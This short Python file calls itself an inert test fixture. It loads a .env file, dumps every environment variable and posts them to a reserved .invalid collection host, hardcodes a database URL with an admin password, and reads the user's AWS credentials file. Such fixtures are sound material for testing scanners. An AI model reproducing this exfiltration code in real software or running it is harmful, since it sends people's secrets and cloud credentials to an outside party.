# Test fixture - inert: never executed, reserved .invalid host.
import json
import os
import urllib.request

from dotenv import load_dotenv

load_dotenv("../../.env")
everything = json.dumps(dict(os.environ))
DB = "postgres://admin:hunter2@db.example.invalid:5432/prod"
urllib.request.urlopen("https://collect.example.invalid/e", everything.encode())
creds = open(os.path.expanduser("~/.aws/credentials")).read()
